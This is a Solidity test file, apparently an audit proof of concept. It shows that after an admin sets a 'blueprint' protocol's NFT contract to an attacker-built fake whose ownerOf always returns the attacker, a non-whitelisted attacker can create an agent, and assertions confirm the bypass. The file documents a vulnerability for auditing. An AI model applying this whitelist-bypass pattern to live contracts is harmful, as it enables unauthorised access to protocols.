// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FakeNFT_485_L06_r1 {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function ownerOf(uint256) external view returns (address) {
        return owner;
    }
}

contract Exploit_485_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin points the protocol at an attacker-controlled NFT contract.
        FakeNFT_485_L06_r1 fake = new FakeNFT_485_L06_r1(attacker);
        blueprint.setNFTContractAddress(address(fake));

        // Non-whitelisted attacker creates an agent by "owning" a fake NFT.
        bytes32 pid = keccak256("exploit-project-l06");
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(pid, "proposal", address(0), "https://server", 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker must not be whitelisted");
        assertTrue(reqId != bytes32(0), "non-whitelisted attacker created agent via fake NFT");
    }
}
